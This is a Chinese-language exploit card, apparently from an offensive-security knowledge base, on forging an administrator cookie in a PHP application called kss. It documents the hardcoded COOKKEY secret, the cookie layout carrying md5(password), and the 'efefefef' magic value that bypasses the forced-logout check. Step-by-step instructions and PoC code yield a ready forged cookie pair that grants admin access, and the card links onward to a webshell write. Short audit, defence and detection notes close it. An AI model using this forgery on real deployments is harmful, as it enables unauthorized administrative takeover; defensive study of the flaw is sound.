---
id: web-generic-auth-cookie-md5-password-cookkey-ver-forge
title: setcookie_function 验签 = md5(value.COOKKEY)：kss_manager 形如 id,username,md5(password),linecode，COOKKEY 硬编码在 _config.php；SQLi 读到口令 md5 即可伪造管理员 cookie（无需明文），linecode 填 efefefef 绕过挤下线校验
type: scenario
domain: web
path: web/generic/auth/cookie
technique: cookie-md5-password-cookkey-ver-forge-linecode-magic
tags:
- php
- cookie
- session
- auth-bypass
- forgery
- md5
- cookie-forgery
- hardcoded-key
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1403
  verified_at: '2026-12-20T02:52:36+08:00'
  notes: 已对照原文及图6/7/8 核对：setcookie_function 写 kss_manager 与 _ver=md5(value.COOKKEY)、COOKKEY=XIpCcfoe_y43 硬编码、value 为 id,username,md5(password),linecode、linecode 特判 efefefef 绕过挤下线、md5("axing147258")=…a191 而库中 …a192（图6）、伪造 kss_manager=1,axing,8ccf03839a8c63a3a9de17fa5ac6a192,efefefef 与 ver=b05a94ffcb3da369a828235012990953（md5 已本地核算一致）访问 kss_admin/admin.php 显示管理员 axing（图7/8），均与原文一致。未实际复现。
url: /docs/web/generic/auth/cookie/web-generic-auth-cookie-md5-password-cookkey-ver-forge/
draft: false
kb_aliases:
- kss_manager_ver
- kss_manager cookie
- COOKKEY 伪造 cookie
- md5(password) cookie
- linecode efefefef
- setcookie_function
- cookie 验签伪造
- 手动计算 cookie 签名
---

## 一句话结论

后台登录成功后 `setcookie_function("kss_manager", $value)` 写两枚 cookie：`kss_manager = id,username,md5(password),linecode`、`kss_manager_ver = md5(value.COOKKEY)`（`COOKKEY` 硬编码在 `kss_inc/_config.php`），服务端只按这组 cookie 验身份，不重新查库比对口令。所以 SQLi 读出 `kss_tb_manager` 的口令 md5 后，不必知道明文也能照格式拼出 `kss_manager=1,axing,8ccf…a192,efefefef` 并算出 `kss_manager_ver=md5(value."XIpCcfoe_y43")=b05a94ffcb3da369a828235012990953`，带这两枚 cookie 直接访问 `kss_admin/admin.php` 即为管理员登录态；linecode 填 `efefefef` 还能跳过「账号被挤下线」校验。

## 原理

- **cookie 值的构造**：登录成功后（kss_admin/index.php）把管理员信息拼成 `$value = $id.",".$username.",".md5($password).",".$linecode`，再调 `setcookie_function("kss_manager", $value)`。
- **setcookie_function 的签验**（kss_inc/function.php）：先 `setcookie($name, $value, ...)`，再写第二枚 `_ver` cookie：`BINDIP==1` 分支为 `md5($value.COOKKEY.客户端特征)`，本次 else 分支为 `md5($value.COOKKEY)`。即 **ver = md5(value 拼接硬编码密钥)**，且是直接 md5 而不是 HMAC。
- **密钥在源码里**：`kss_inc/_config.php` 写死 `define("COOKKEY", "XIpCcfoe_y43");`（另有 COOKKEY2，本路径未用）；拿到（解密后的）源码即得。
- **值可外部拼出**：value 的 4 段——id=1、username、md5(password)、linecode——username 与 password 的 md5 都可从 SQLi 读出（见同文盲注卡）；linecode 可自选。
- **linecode 的魔法值**：kss_inc/db_function.php 的挤下线判断 `if ($user['linecode'] != $info[3] && "efefefef" != $info[3] && $user['username'] != "test01")` 才提示被挤下线——把 cookie 第 4 段 linecode 填固定串 `efefefef` 即跳过该检查（用户名 `test01` 是另一硬编码豁免）。
- **为什么 md5 就够、不需要明文**：鉴权只用 cookie 值 + ver 验签，不再比对数据库口令。本题里管理员真实口令还被改过末字节（`md5("axing147258")` 实得 …a191，库中存的是 …a192；somd5/cmd5 的相似匹配把 axing147258 认成明文是误导），明文登录走不通，正好直接用 SQLi 读到的 md5 伪造 cookie。
- **BINDIP**：若部署开启绑 IP 的 `BINDIP==1` 分支，`_ver` 需要按 `md5(value.COOKKEY.客户端特征函数返回值)` 计算；本次环境命中 else 分支 `md5(value.COOKKEY)`。

## 触发条件

- 应用把身份字段放 cookie（甚至带 md5(password)），并以固定密钥做 `md5(value.KEY)` 形式签名；KEY 能通过源码泄露/解密源码/备份/前一步 getshell 获得。
- 能读到管理员的用户名与口令 md5（如 SQLi 读出 `kss_tb_manager.password`、注册/越权泄露 hash）。
- 服务端只验 cookie 的签名与值、不二次校验会话/口令时效；linecode 等附加字段可自选，或存在 `efefefef` 这类特判值。
- 能设置 cookie 访问后台（kss_admin/admin.php）并确认该 cookie 名与格式未被改。

## 利用步骤

1. 源码审计：登录成功处 `setcookie_function("kss_manager", id.",".username.",".md5($password).",".$linecode)`；`kss_inc/function.php` 的 `setcookie_function` 里 `_ver = md5($value.COOKKEY)`；`kss_inc/_config.php` 的 `define("COOKKEY","XIpCcfoe_y43")`；`db_function.php` 里 `"efefefef"` 特判。
2. 用 SQLi 盲注拿到 username（axing）与 password 字段的 md5（8ccf03839a8c63a3a9de17fa5ac6a192）。
3. 拼值：`kss_manager = 1,axing,<md5>,efefefef`（id=1，username，md5(password)，linecode 填 efefefef）。
4. 算 ver：`md5("1,axing,<md5>,efefefef"."XIpCcfoe_y43")`；原文示例 = `b05a94ffcb3da369a828235012990953`。
5. 浏览器/Burp 替换两枚 cookie（`kss_manager`、`kss_manager_ver`）后访问 `/kss_admin/admin.php`：页面进入后台（原文截图「管理员: axing」）；再走后台先天升级写 webshell（同文另一卡）。
6. 如遇 BINDIP==1 部署，按分支补算绑 IP 的 ver。

## PoC

```php
// kss_admin/index.php 登录成功后（原文解码后的代码，变量名已还原）
$_obfuscate_i4mRjZCJlZCGk4_UioyHk4k['logintype'] = 1;
$value = $_obfuscate_kY_OlYeUlIiVjo6Hio_MkpI['id'].","
       . $_obfuscate_h4eSk4uGiZCKhoyNkIiTlI8.","
       . md5($_obfuscate_jZOIiIiJkJOGiY_KjoaGh4c).","
       . $_obfuscate_kI6PjYmLhpGMk4qGjZSHlIg;
setcookie_function("kss_manager", $value);
```

```php
// kss_inc/function.php：setcookie_function 的签验（原文）
setcookie($name, $value, 0, "/", NULL, NULL, TRUE);
if (BINDIP == 1) {
    setcookie($name."_ver", md5($value.COOKKEY.f()), 0, "/", NULL, NULL, TRUE);
} else {
    setcookie($name."_ver", md5($value.COOKKEY), 0, "/", NULL, NULL, TRUE);
}
```

```text
# kss_inc/_config.php
define("COOKKEY", "XIpCcfoe_y43");

# 伪造（SQLi 已读出 md5 = 8ccf03839a8c63a3a9de17fa5ac6a192）
kss_manager     = 1,axing,8ccf03839a8c63a3a9de17fa5ac6a192,efefefef
kss_manager_ver = md5("1,axing,8ccf03839a8c63a3a9de17fa5ac6a192,efefefef" + "XIpCcfoe_y43")
                = b05a94ffcb3da369a828235012990953
```

## 变体与关联

- 关联：[[web-generic-sqli-payment-callback-serialno-trim-concat-boolean-blind]]（前置：SQLi 读出 username 与口令 md5）、[[web-php-rce-admin-update-pakname-traversal-reflected-sqli-write-webup]]（同文后续：伪造 cookie 进后台后 admin_update 写 webshell）。
- 同类：cookie 里放「身份字段 + md5 拼接签名」且密钥硬编码/源码可见的场景（web/generic/auth/cookie 下 md5-sign 类卡）——思路是找 KEY、按代码顺序拼值、算 md5；本条同时展示「只有口令 md5 没有明文也可伪造」。
- 变体：`md5(value.KEY)` 是直接拼接 md5，不是 HMAC，无密钥时先找源码泄露/配置泄露；BINDIP=1 时把 IP/客户端特征拼进去。
- 边界：服务端若二次校验会话状态/口令更新时间，静态伪造 cookie 可能失效；linecode 若不使用 efefefef 而需与 DB 一致，可借 SQLi 一并读出；username 含逗号或字段顺序变化需按实际代码调整。

## 检测与防御

- 审计：grep `setcookie(` 且值由身份字段与 md5 拼接；grep 硬编码密钥 `define("COOKKEY"...`；检查 cookie 里是否直接带口令哈希 `md5($password)`。
- 防御：cookie 不放口令哈希；签名用 HMAC 并配随机密钥，密钥不入源码/仓库；服务端二次校验会话有效性；去掉 `efefefef`/`test01` 这类魔法值特判。
- 检测：同一账号新 IP/UA 持 cookie 登录却无登录记录；cookie 第 3 段为 32 位 md5、第 4 段为固定值；_ver 签名被高频试错。
